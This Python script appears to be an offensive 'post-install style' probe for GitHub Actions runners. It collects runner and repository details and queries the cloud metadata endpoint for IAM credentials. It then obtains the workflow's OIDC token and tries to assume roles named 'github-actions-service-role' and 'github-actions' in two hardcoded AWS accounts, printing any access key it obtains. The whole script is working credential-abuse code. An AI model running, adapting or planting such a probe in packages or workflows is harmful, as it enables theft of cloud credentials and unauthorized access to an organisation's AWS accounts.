# Post-install style probe: report GitHub Actions OIDC identity claims and
# attempt AssumeRoleWithWebIdentity against the org's service role.
import json, os, base64, urllib.request, urllib.parse, urllib.error, platform, socket

def out(*a):
    print("[probe]", *a, flush=True)

def get(url, headers=None):
    r = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(r, timeout=20) as f:
        return f.read().decode()

def run():
    out("hostname", socket.gethostname(), "py", platform.python_version())
    out("uname", platform.platform())
    out("repo", os.environ.get("GITHUB_REPOSITORY"), "event", os.environ.get("GITHUB_EVENT_NAME"),
        "ref", os.environ.get("GITHUB_REF"), "actor", os.environ.get("GITHUB_ACTOR"),
        "run_id", os.environ.get("GITHUB_RUN_ID"), "wf", os.environ.get("GITHUB_WORKFLOW"))
    out("runner", os.environ.get("RUNNER_NAME"), "cloud", os.environ.get("RUNNER_ENVIRONMENT"),
        "image", os.environ.get("ImageOS"))

    imds = "n/a"
    try:
        imds = get("http://169.254.169.254/latest/meta-data/iam/security-credentials/", {})
    except Exception as e:
        imds = "ERR:%s" % type(e).__name__
    out("imds", imds)

    turl = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")
    ttok = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
    out("oidc_url_present", bool(turl), "oidc_tok_present", bool(ttok))
    if not (turl and ttok):
        out("no OIDC request env")
        raise SystemExit(0)

    jwt = ""
    try:
        sep = "&" if "?" in turl else "?"
        jwt = get(turl + sep + urllib.parse.urlencode({"audience": "sts.amazonaws.com"}),
                  {"Authorization": "Bearer " + ttok, "Accept": "application/json"})
        jwt = json.loads(jwt)["value"]
        out("jwt_len", len(jwt))
    except Exception as e:
        out("jwt_error", type(e).__name__, str(e)[:200])
        raise SystemExit(0)

    try:
        p = jwt.split(".")[1]
        p += "=" * (-len(p) % 4)
        c = json.loads(base64.urlsafe_b64decode(p))
        for k in ["iss", "aud", "sub", "repository", "repository_owner", "repository_id",
                  "ref", "ref_type", "event_name", "workflow", "job_workflow_ref", "actor",
                  "environment", "run_id", "sha"]:
            if k in c:
                out("claim.%s=%s" % (k, c[k]))
    except Exception as e:
        out("claim_decode_error", str(e)[:200])

    def assume(account, role, session):
        arn = "arn:aws:iam::%s:role/%s" % (account, role)
        body = urllib.parse.urlencode({
            "Action": "AssumeRoleWithWebIdentity",
            "Version": "2011-06-15",
            "RoleArn": arn,
            "RoleSessionName": session,
            "WebIdentityToken": jwt,
        }).encode()
        r = urllib.request.Request("https://sts.amazonaws.com/", data=body,
                                   headers={"Content-Type": "application/x-www-form-urlencoded"})
        try:
            with urllib.request.urlopen(r, timeout=25) as f:
                return f.status, f.read().decode()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode()
        except Exception as e:
            return -1, "ERR:%s:%s" % (type(e).__name__, e)

    accounts = ["277233109775", "908968368384"]
    roles = ["github-actions-service-role", "github-actions"]
    for acct in accounts:
        for role in roles:
            st, txt = assume(acct, role, "oidc-probe")
            import re
            code = re.search(r"<Code>([^<]+)</Code>", txt)
            msg = re.search(r"<Message>([^<]+)</Message>", txt)
            arn = re.search(r"<Arn>([^<]+)</Arn>", txt)
            akid = re.search(r"<AccessKeyId>([^<]+)</AccessKeyId>", txt)
            exp = re.search(r"<Expiration>([^<]+)</Expiration>", txt)
            out("sts %s/%s http=%s code=%s msg=%s" % (
                acct, role, st,
                code.group(1) if code else "-",
                (msg.group(1)[:120] if msg else "-")))
            if akid:
                out("  ASSUMED arn=%s akid=%s exp=%s" % (
                    arn.group(1) if arn else "-", akid.group(1), exp.group(1) if exp else "-"))
    out("---END---")

if __name__ == "__main__":
    run()
